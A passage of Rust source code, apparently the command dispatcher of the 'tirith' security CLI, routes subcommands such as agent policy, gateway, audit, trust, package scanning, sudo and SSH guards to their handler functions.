            AgentAction::Policy { action } => match action {
                AgentPolicyAction::Init {
                    log,
                    force,
                    format,
                    json,
                } => {
                    let (_, json) = HumanJsonFormat::resolve(format, json);
                    cli::agent::policy_init(log.as_deref(), force, json)
                }
            },
            AgentAction::Allow {
                kind,
                tool,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::agent::allow(&kind, tool.as_deref(), json)
            }
            AgentAction::Block {
                kind,
                payload,
                command_pattern,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::agent::block(&kind, payload.as_deref(), &command_pattern, json)
            }
            AgentAction::Current { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::agent::current(json)
            }
        },

        Commands::Gateway { action } => match action {
            GatewayAction::Run {
                upstream_bin,
                upstream_arg,
                config,
                filter_output,
                capsule,
                mcp_server_identity,
                approve_descriptors,
            } => cli::gateway::run_gateway_with_options(
                &upstream_bin,
                &upstream_arg,
                &config,
                cli::gateway::GatewayOptions {
                    filter_output,
                    capsule,
                    mcp_server_identity,
                    approve_descriptors,
                },
            ),
            GatewayAction::ValidateConfig { config } => cli::gateway::validate_config(&config),
        },

        Commands::Setup {
            tool,
            profile,
            agents,
            plan_only,
            operation_id,
            json,
            shell,
            scope,
            with_mcp,
            install_zshenv,
            dry_run,
            remove,
            force,
            update_configs,
        } => {
            if tool == "recommended" {
                if with_mcp
                    || install_zshenv
                    || remove
                    || force
                    || update_configs
                    || scope.as_deref().is_some_and(|scope| scope != "user")
                {
                    eprintln!("tirith setup recommended: choose personal --scope user, --shell, --profile, and explicit --agent selections; repair and host-specific flags require their own setup command");
                    1
                } else {
                    cli::recommended_setup::run(
                        shell.as_deref(),
                        profile.as_deref(),
                        &agents,
                        operation_id,
                        dry_run,
                        plan_only,
                        json,
                    )
                }
            } else if profile.is_some()
                || !agents.is_empty()
                || plan_only
                || operation_id.is_some()
                || json
            {
                eprintln!("tirith setup: --profile, --agent, --plan-only, --operation-id and --json require tool 'recommended'");
                1
            } else if tool == "shell" {
                if scope.is_some() || with_mcp || install_zshenv || update_configs {
                    eprintln!("tirith setup shell: only --shell, --dry-run, --force, and --remove apply to personal shell setup");
                    1
                } else {
                    cli::setup::shell_service::run_cli(shell.as_deref(), remove, force, dry_run)
                }
            } else if remove || shell.is_some() {
                eprintln!("tirith setup: --remove and --shell require tool 'shell'");
                1
            } else {
                cli::setup::run(
                    &tool,
                    scope.as_deref(),
                    with_mcp,
                    install_zshenv,
                    dry_run,
                    force,
                    update_configs,
                )
            }
        }

        Commands::Policy { action } => match action {
            PolicyAction::Team { action } => cli::team_connection::run(action),
            PolicyAction::Init {
                force,
                minimal,
                template,
            } => cli::policy::init(force, minimal, template.as_deref()),
            PolicyAction::Validate {
                path_pos,
                path,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::policy::validate(path_pos.or(path).as_deref(), json)
            }
            PolicyAction::Effective {
                format,
                json,
                runtime,
                local_only: _,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::policy::effective(json, runtime)
            }
            PolicyAction::Test {
                command,
                file,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::policy::test(command.as_deref(), file.as_deref(), json)
            }
            PolicyAction::Profile {
                name,
                dry_run,
                json,
            } => cli::policy::apply_profile(&name, dry_run, json),
            PolicyAction::Rollout { action } => match action {
                PolicyRolloutAction::Prepare {
                    profile,
                    scope,
                    commands,
                    shell,
                    interactive,
                    operation_id,
                    json,
                } => cli::rollout::prepare_cli(
                    tirith_core::protection_profiles::ProtectionProfile::parse(&profile)
                        .expect("clap validates profile"),
                    match scope.as_str() {
                        "org" => cli::managed_policy::ProfileScope::Org,
                        "user" => cli::managed_policy::ProfileScope::User,
                        _ => unreachable!("clap validates rollout scope"),
                    },
                    commands,
                    shell,
                    interactive,
                    operation_id.as_deref(),
                    json,
                ),
                PolicyRolloutAction::Show { id, json } => {
                    cli::rollout::operation_cli(&id, "show", json)
                }
                PolicyRolloutAction::Activate { id, json } => {
                    cli::rollout::operation_cli(&id, "activate", json)
                }
                PolicyRolloutAction::Undo { id, json } => {
                    cli::rollout::operation_cli(&id, "undo", json)
                }
            },
            PolicyAction::Setting {
                name,
                value,
                rule,
                dry_run,
                json,
            } => cli::profile_service::setting_cli(&name, &value, rule.as_deref(), dry_run, json),
            PolicyAction::Operation { id, action, json } => {
                cli::profile::operation(&id, &action, json)
            }
            PolicyAction::Simulate {
                command,
                shell,
                interactive,
                proposed_policy,
                session,
                json,
            } => cli::policy::simulate(
                &command,
                shell,
                interactive,
                proposed_policy.as_deref(),
                session.as_deref(),
                json,
            ),
            PolicyAction::Tune {
                from_audit,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::policy::tune(from_audit, json)
            }
        },

        Commands::Rule { action } => match action {
            RuleAction::Test {
                rule,
                input,
                shell,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::rule::test(&rule, &input, &shell, json)
            }
            RuleAction::Validate { path, format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::rule::validate(path.as_deref(), json)
            }
            RuleAction::Explain { rule, format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::rule::explain(&rule, json)
            }
        },

        Commands::HookEvent {
            integration,
            hook_type,
            event,
            elapsed_ms,
            detail,
        } => cli::hook_event::run(
            &integration,
            &hook_type,
            &event,
            elapsed_ms,
            detail.as_deref(),
        ),

        Commands::Audit { action } => match action {
            AuditAction::ExportSegment {
                segment_id,
                operation_id,
                apply,
                json,
            } => cli::audit_retention::segment(
                operation_id,
                cli::setup::audit_segments::SegmentChange::Export { segment_id },
                apply,
                json,
            ),
            AuditAction::DeleteSegment {
                segment_id,
                acknowledge_irreversible,
                operation_id,
                apply,
                json,
            } => cli::audit_retention::segment(
                operation_id,
                cli::setup::audit_segments::SegmentChange::Delete {
                    segment_id,
                    acknowledge_irreversible,
                },
                apply,
                json,
            ),
            AuditAction::Rotate {
                operation_id,
                apply,
                json,
            } => cli::audit_retention::rotate(operation_id, apply, json),
            AuditAction::Feedback {
                event_id,
                expectation,
                operation_id,
                dry_run,
                json,
            } => cli::feedback::run(event_id, expectation, operation_id, dry_run, json),
            AuditAction::Recent {
                limit,
                since,
                until,
                action,
                rule,
                json,
            } => cli::history::recent(limit, since, until, action, rule, json),
            AuditAction::Export {
                format,
                since,
                until,
                session,
                action,
                rule_id,
                entry_type,
            } => {
                let format_str = match format {
                    AuditExportFormat::Json => "json",
                    AuditExportFormat::Csv => "csv",
                };
                cli::audit::export(
                    format_str,
                    since.as_deref(),
                    until.as_deref(),
                    session.as_deref(),
                    action.as_deref(),
                    &rule_id,
                    &entry_type,
                )
            }
            AuditAction::Stats {
                session,
                format,
                json,
                entry_type,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::audit::stats(session.as_deref(), json, &entry_type)
            }
            AuditAction::Report {
                format,
                since,
                entry_type,
            } => {
                let format_str = match format {
                    AuditReportFormat::Markdown => "markdown",
                    AuditReportFormat::Json => "json",
                    AuditReportFormat::Html => "html",
                };
                cli::audit::report(format_str, since.as_deref(), &entry_type)
            }
            AuditAction::Verify {
                expected_head,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::audit::verify(expected_head.as_deref(), json)
            }
        },

        Commands::Receipt { action } => match action {
            ReceiptAction::Last { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::receipt::last(json)
            }
            ReceiptAction::List { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::receipt::list(json)
            }
            ReceiptAction::Verify {
                sha256,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::receipt::verify(&sha256, json)
            }
        },

        Commands::Checkpoint { action } => match action {
            CheckpointAction::Create {
                paths,
                trigger,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::checkpoint::create_checkpoint(&paths, trigger.as_deref(), json)
            }
            CheckpointAction::List { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::checkpoint::list_checkpoints(json)
            }
            CheckpointAction::Restore { id, format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::checkpoint::restore_checkpoint(&id, json)
            }
            CheckpointAction::Diff { id, format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::checkpoint::diff_checkpoint(&id, json)
            }
            CheckpointAction::Purge { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::checkpoint::purge_checkpoints(json)
            }
            CheckpointAction::Watch {
                paths,
                with_net_hints,
                format,
                json,
                command,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::checkpoint::watch(&command, &paths, with_net_hints, json)
            }
        },

        Commands::Pending { action } => match action {
            PendingAction::List { json } => cli::pending::list(json),
            PendingAction::Resolve { id, action, reason } => {
                cli::pending::resolve(&id, &action, reason)
            }
            PendingAction::Export { output } => cli::pending::export(output),
        },

        Commands::Activate { key } => cli::license_cmd::activate(&key),

        Commands::License {
            action,
            format,
            json,
        } => {
            let (_, json) = HumanJsonFormat::resolve(format, json);
            match action {
                None => cli::license_cmd::show(json),
                Some(LicenseAction::Deactivate) => cli::license_cmd::deactivate(),
                Some(LicenseAction::Refresh) => cli::license_cmd::refresh(),
            }
        }

        Commands::Trust { action } => match action {
            TrustAction::Add {
                pattern,
                rule,
                all_rules,
                ttl,
                permanent,
                broad,
                reason,
                scope,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::trust_lifecycle::add(
                    &pattern,
                    rule.as_deref(),
                    ttl.as_deref(),
                    permanent,
                    broad,
                    all_rules,
                    reason.as_deref(),
                    scope.as_str(),
                    json,
                )
            }
            TrustAction::Expiry {
                id,
                ttl,
                permanent,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::trust_lifecycle::change_expiry(&id, ttl.as_deref(), permanent, json)
            }
            TrustAction::Revoke { id, format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::trust_lifecycle::revoke(&id, json)
            }
            TrustAction::Migrate {
                scope,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::trust_lifecycle::migrate(scope.as_str(), json)
            }
            TrustAction::List {
                rule,
                format,
                json,
                expired,
                scope,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::trust_lifecycle::list(rule.as_deref(), expired, scope.as_str(), json)
            }
            TrustAction::Explain {
                pattern,
                scope,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::trust_lifecycle::explain(&pattern, scope.as_str(), json)
            }
            TrustAction::Diff { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::trust::diff(json)
            }
            TrustAction::Remove {
                pattern,
                rule,
                scope,
            } => cli::trust_lifecycle::remove(&pattern, rule.as_deref(), scope.as_str()),
            TrustAction::Last => cli::trust::last(),
            TrustAction::FromLastTrigger { apply } => cli::trust::from_last_trigger(apply),
            TrustAction::Gc {
                expired,
                scope,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                let _ = expired;
                cli::trust_lifecycle::gc(scope.as_str(), json)
            }
            TrustAction::Prune {
                expired,
                scope,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                let _ = expired;
                cli::trust_lifecycle::gc(scope.as_str(), json)
            }
            TrustAction::Audit {
                since,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::trust::audit(since.as_deref(), json)
            }
        },

        Commands::Init {
            shell,
            prompt_status,
        } => cli::init::run(shell.as_deref(), prompt_status),

        // The mutually-exclusive mode flags collapse to one `mode` string; `None` = auto-detect.
        Commands::Onboard {
            repo,
            team,
            ai_agent_heavy,
            apply,
            json,
        } => {
            let mode = if repo {
                Some("repo")
            } else if team {
                Some("team")
            } else if ai_agent_heavy {
                Some("ai-agent-heavy")
            } else {
                None
            };
            cli::onboard::run(mode, apply, json)
        }

        Commands::Dashboard {
            action,
            no_browser,
            json,
            require_service_id,
        } => {
            if require_service_id.is_some()
                && !matches!(&action, None | Some(DashboardAction::Open { .. }))
            {
                eprintln!("tirith dashboard: --require-service-id is supported only for dashboard and dashboard open");
                1
            } else {
                match action {
                    None => cli::control::open(no_browser, json, require_service_id.as_deref()),
                    Some(DashboardAction::Open { no_browser, json }) => {
                        cli::control::open(no_browser, json, require_service_id.as_deref())
                    }
                    Some(DashboardAction::ControlServe { startup_id }) => {
                        cli::control::serve(&startup_id)
                    }
                    Some(DashboardAction::Export { out, json }) => {
                        cli::dashboard::export(out.as_deref(), json)
                    }
                    Some(DashboardAction::Serve { port, json }) => {
                        cli::dashboard::serve(port, json)
                    }
                }
            }
        }

        Commands::PromptStatus {
            short,
            format,
            json,
        } => {
            let (_, json) = HumanJsonFormat::resolve(format, json);
            cli::prompt_status::run(short, json)
        }

        Commands::Status {
            json,
            require_verified_blocking,
        } => {
            if require_verified_blocking {
                cli::status::run_with_requirement(json, true)
            } else {
                cli::status::run(json)
            }
        }

        Commands::Warnings {
            clear,
            session,
            format,
            json,
            summary,
            hidden,
        } => {
            let (_, json) = HumanJsonFormat::resolve(format, json);
            cli::warnings::run(clear, session.as_deref(), json, summary, hidden)
        }

        Commands::Package { action } => match action {
            PackageAction::Risk {
                ecosystem,
                name,
                path,
                online,
                offline,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::package::risk(&ecosystem, &name, path.as_deref(), online, offline, json)
            }
            PackageAction::Explain {
                ecosystem,
                name,
                path,
                online,
                offline,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::package::explain(&ecosystem, &name, path.as_deref(), online, offline, json)
            }
            PackageAction::Scan {
                installed,
                lockfile,
                path,
                online,
                offline,
                max_installed_entries,
                non_interactive,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::package::scan(
                    installed,
                    lockfile.as_deref(),
                    path.as_deref(),
                    online,
                    offline,
                    max_installed_entries,
                    non_interactive,
                    json,
                )
            }
            PackageAction::Inspect {
                artifact,
                ecosystem,
                artifact_set,
                installed,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::package::inspect(
                    &artifact,
                    artifact_set.as_deref(),
                    installed.as_deref(),
                    json,
                    ecosystem.map(LocalArtifactEcosystem::into_core),
                )
            }
        },

        Commands::Ecosystem { action } => match action {
            EcosystemAction::Scan {
                path,
                online,
                offline,
                installed,
                max_installed_entries,
                non_interactive,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::ecosystem::scan(
                    path.as_deref(),
                    online,
                    offline,
                    installed,
                    max_installed_entries,
                    non_interactive,
                    json,
                )
            }
        },

        Commands::ThreatDb { action } => match action {
            ThreatDbAction::Update { force, background } => {
                cli::threatdb_cmd::update(force, background)
            }
            ThreatDbAction::FinishLookups => cli::late_lookups::finish(),
            ThreatDbAction::Status { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::threatdb_cmd::status(json)
            }
            ThreatDbAction::Explain {
                indicator,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::threatdb_cmd::explain(&indicator, json)
            }
            ThreatDbAction::Sources { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::threatdb_cmd::sources(json)
            }
            ThreatDbAction::Health { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::threatdb_cmd::health(json)
            }
            ThreatDbAction::Diff {
                since,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::threatdb_cmd::diff(&since, json)
            }
        },

        Commands::Doctor {
            format,
            json,
            reset_bash_safe_mode,
            fix,
            yes,
            simulate_enter,
            compat,
            bundle,
            bundle_preview,
            bundle_operation,
            bundle_incident,
            quick,
            verify_shell,
        } => {
            let (_, json) = HumanJsonFormat::resolve(format, json);
            if verify_shell {
                cli::shell_verification::instructions(json)
            } else if bundle {
                cli::support_bundle::run(bundle_preview, bundle_operation, bundle_incident, json)
            } else {
                cli::doctor::run(
                    json,
                    reset_bash_safe_mode,
                    fix,
                    yes,
                    simulate_enter,
                    compat,
                    false,
                    quick,
                )
            }
        }

        Commands::Completions { shell } => cli::completions::run(shell),

        Commands::Lsp => cli::lsp::run(),

        Commands::Manpage => cli::manpage::run(),

        Commands::VerifySelf { format, json } => {
            let (_, json) = HumanJsonFormat::resolve(format, json);
            cli::selfupdate::verify_self(json)
        }

        Commands::Update {
            allow_unsigned,
            rollback,
            dry_run,
            yes,
            format,
            json,
        } => {
            let (_, json) = HumanJsonFormat::resolve(format, json);
            cli::selfupdate::update(allow_unsigned, rollback, dry_run, yes, json)
        }

        Commands::Version {
            provenance,
            format,
            json,
        } => {
            let (_, json) = HumanJsonFormat::resolve(format, json);
            cli::selfupdate::version(provenance, json)
        }

        Commands::View {
            path,
            max_bytes,
            json,
        } => {
            let path_arg = match path.as_deref() {
                None | Some("-") => None,
                Some(p) => Some(std::path::PathBuf::from(p)),
            };
            cli::view::run(path_arg.as_deref(), max_bytes, json)
        }

        Commands::Output { action } => match action {
            OutputAction::Wrap { action } => cli::output_guard::run(&action),
        },

        Commands::Share {
            path,
            target,
            out,
            json,
        } => {
            // value_parser already constrained `target`; this is defensive.
            let audience = match cli::share::parse_audience(&target) {
                Ok(a) => a,
                Err(msg) => {
                    eprintln!("tirith share: {msg}");
                    std::process::exit(2);
                }
            };
            let path_arg = match path.as_deref() {
                None | Some("-") => None,
                Some(p) => Some(std::path::PathBuf::from(p)),
            };
            let out_arg = cli::share::resolve_out_path(out.as_deref());
            cli::share::share(path_arg.as_deref(), out_arg.as_deref(), audience, json)
        }

        Commands::Redact { audience, json } => {
            let aud = match cli::share::parse_audience(&audience) {
                Ok(a) => a,
                Err(msg) => {
                    eprintln!("tirith redact: {msg}");
                    std::process::exit(2);
                }
            };
            cli::share::redact_stdin(aud, json)
        }

        Commands::Clipboard { action } => match action {
            ClipboardAction::Copy {
                path,
                redact,
                audience,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::clipboard::copy(&path, redact, audience.as_deref(), json)
            }
            ClipboardAction::Scan { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::clipboard::scan(json)
            }
            ClipboardAction::Guard { action } => match action {
                GuardAction::InstallService {
                    apply,
                    format,
                    json,
                } => {
                    let (_, json) = HumanJsonFormat::resolve(format, json);
                    cli::clipboard::install_service(apply, json)
                }
                GuardAction::UninstallService { format, json } => {
                    let (_, json) = HumanJsonFormat::resolve(format, json);
                    cli::clipboard::uninstall_service(json)
                }
                GuardAction::Status { format, json } => {
                    let (_, json) = HumanJsonFormat::resolve(format, json);
                    cli::clipboard::status(json)
                }
            },
            ClipboardAction::Daemon {
                foreground,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                if !foreground {
                    eprintln!(
                        "tirith clipboard daemon: --foreground is required (this binary has no background mode; use `tirith clipboard guard install-service` to run under launchd/systemd)"
                    );
                    std::process::exit(2);
                }
                cli::clipboard::daemon_foreground(json)
            }
            ClipboardAction::Watch { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::clipboard::watch(json)
            }
        },

        Commands::Logs { action } => match action {
            LogsAction::Scan { path, format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::logs::scan(&path, json)
            }
            LogsAction::Summarize {
                path,
                safe_for_agent,
                max_lines,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::logs::summarize(&path, safe_for_agent, max_lines, json)
            }
            LogsAction::Redact {
                path,
                audience,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::logs::redact(&path, &audience, json)
            }
        },

        Commands::Context { action } => match action {
            ContextAction::Status { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::context::status(json)
            }
            ContextAction::Guard {
                action,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::context::guard(&action, json)
            }
            ContextAction::Label {
                label_key,
                criticality,
                scope,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                let parsed_scope = match cli::context::LabelScope::parse(&scope) {
                    Some(s) => s,
                    None => {
                        eprintln!(
                            "tirith context label: --scope must be 'user' or 'repo' (got {scope})"
                        );
                        std::process::exit(2);
                    }
                };
                cli::context::label(&label_key, &criticality, parsed_scope, json)
            }
        },

        Commands::Ssh { action } => match action {
            SshAction::Guard {
                action,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::ssh::guard(&action, json)
            }
            SshAction::Label {
                host,
                criticality,
                scope,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                let parsed_scope = match cli::ssh::LabelScope::parse(&scope) {
                    Some(s) => s,
                    None => {
                        eprintln!(
                            "tirith ssh label: --scope must be 'user' or 'repo' (got {scope})"
                        );
                        std::process::exit(2);
                    }
                };
                cli::ssh::label(&host, &criticality, parsed_scope, json)
            }
            SshAction::Bootstrap {
                target,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::ssh::bootstrap_stub(&target, json)
            }
        },

        Commands::Iac { action } => match action {
            IacAction::Guard {
                action,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::iac::guard(&action, json)
            }
            IacAction::CheckPlan {
                plan,
                tool,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::iac::check_plan(&plan, tool.as_deref(), json)
            }
            IacAction::RequirePlanBeforeApply {
                action,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::iac::require_plan_before_apply(&action, json)
            }
        },

        Commands::Sudo { action } => match action {
            SudoAction::Guard {
                action,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::sudo::guard(&action, json)
            }
            SudoAction::Session { action } => match action {
                SudoSessionAction::Start {
                    ttl,
                    reason,
                    format,
                    json,
                } => {
                    let (_, json) = HumanJsonFormat::resolve(format, json);
                    cli::sudo::session_start(ttl.as_deref(), reason.as_deref(), json)
                }
                SudoSessionAction::End { format, json } => {
                    let (_, json) = HumanJsonFormat::resolve(format, json);
                    cli::sudo::session_end(json)
                }
                SudoSessionAction::Status { format, json } => {
                    let (_, json) = HumanJsonFormat::resolve(format, json);
                    cli::sudo::session_status(json)
                }
            },
            SudoAction::RequireReason {
                action,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::sudo::require_reason(&action, json)
            }
        },

        Commands::Devcontainer { action } => match action {
            DevcontainerAction::Guard {
                action,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::devcontainer::guard(&action, json)
            }
            DevcontainerAction::Inject {
                path,
                create,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::devcontainer::inject(path.as_deref(), create, json)
            }
        },

        Commands::Codespaces { action } => match action {
            CodespacesAction::Setup { path, format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::codespaces::setup(path.as_deref(), json)
            }
            CodespacesAction::Inject {
                path,
                create,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::codespaces::inject(path.as_deref(), create, json)
            }
        },

        Commands::Hygiene { action } => match action {
            HygieneAction::Scan { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::hygiene::scan(json)
            }
            HygieneAction::Fix {
                dry_run,
                yes,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::hygiene::fix(dry_run, yes, json)
            }
        },
        Commands::Persistence { action } => match action {
            PersistenceAction::Scan { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::persistence::scan(json)
            }
            PersistenceAction::Diff { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::persistence::diff(json)
            }
            PersistenceAction::Watch {
                interval,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::persistence::watch(interval, json)
            }
        },
        Commands::Aliases { action } => match action {
            AliasesAction::Scan {
                include_runtime,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::aliases::scan(include_runtime, json)
            }
            AliasesAction::Explain {
                name,
                include_runtime,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::aliases::explain(&name, include_runtime, json)
            }
        },
        Commands::Env { action } => match action {
            EnvAction::Guard {
                action,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::env_guard::guard(&action, json)
            }
            EnvAction::Diff {
                reset,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::env_guard::diff(reset, json)
            }
            EnvAction::Explain { var, format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::env_guard::explain(&var, json)
            }
            EnvAction::Graph {
                installed,
                dot,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                let graph_format = cli::provenance::GraphFormat::resolve(json, dot);
                cli::provenance::run(
                    cli::provenance::GraphTarget::InstalledEnv(installed),
                    graph_format,
                )
            }
            EnvAction::Snapshot => cli::env_guard::snapshot_write(),
        },
        Commands::Exec { action } => match action {
            ExecAction::Check { bin, format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::exec::check(&bin, json)
            }
            ExecAction::Provenance { path, format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::exec::provenance(&path, json)
            }
            ExecAction::Guard {
                action,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::exec::guard(&action, json)
            }
        },
        Commands::Path { action } => match action {
            PathAction::Audit { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::path::audit(json)
            }
            PathAction::Watch {
                interval,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::path::watch(interval, json)
            }
            PathAction::Which {
                cmd,
                secure,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::path::which(&cmd, secure, json)
            }
        },
        Commands::Hooks { action } => match action {
            HooksAction::Scan { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::hooks::scan(json)
            }
            HooksAction::Guard {
                action,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::hooks::guard(&action, json)
            }
            HooksAction::Explain { name, format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::hooks::explain(&name, json)
            }
        },
        Commands::Preview {
            format,
            json,
            command,
        } => {
            let (_, json) = HumanJsonFormat::resolve(format, json);
            cli::preview::run(&command.join(" "), json)
        }
        Commands::Watch {
            paths,
            with_net_hints,
            format,
            json,
            command,
        } => {
            let (_, json) = HumanJsonFormat::resolve(format, json);
            // Identical impl to `tirith checkpoint watch` (CheckpointAction::Watch).
            cli::checkpoint::watch(&command, &paths, with_net_hints, json)
        }
        Commands::Taint { action } => match action {
            TaintAction::List { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::taint::list(json)
            }
            TaintAction::Explain { file, format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::taint::explain(&file, json)
            }
            TaintAction::Clear {
                file,
                yes,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::taint::clear(&file, yes, json)
            }
        },
        Commands::Intend {
            intent,
            explain,
            format,
            json,
            command,
            shell,
        } => {
            let (_, json) = HumanJsonFormat::resolve(format, json);
            cli::intent::run(&intent, &command.join(" "), explain, json, &shell)
        }
        Commands::Baseline { action } => match action {
            BaselineAction::Learn { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::baseline::learn(json)
            }
            BaselineAction::Status { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::baseline::status(json)
            }
            BaselineAction::Reset { yes, format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::baseline::reset(yes, json)
            }
        },
        Commands::CommandCard { action } => match action {
            CommandCardAction::Create {
                command,
                shell,
                expected_domain,
                script_sha256,
                writes,
                requires_sudo,
                expires,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                match shell.parse::<tirith_core::tokenize::ShellType>() {
                    Ok(shell) => cli::command_card::create(
                        command,
                        shell,
                        expected_domain,
                        script_sha256,
                        writes,
                        requires_sudo,
                        expires,
                        json,
                    ),
                    Err(error) => {
                        if json {
                            let _ = cli::write_json_stdout(
                                &serde_json::json!({ "error": error }),
                                "tirith command-card create: failed to write JSON output",
                            );
                        } else {
                            eprintln!(
                                "tirith command-card create: {}",
                                cli::sanitize_for_human_output(&error, false)
                            );
                        }
                        2
                    }
                }
            }
            CommandCardAction::Sign {
                key,
                shell,
                command,
                card,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                match shell.parse::<tirith_core::tokenize::ShellType>() {
                    Ok(shell) => {
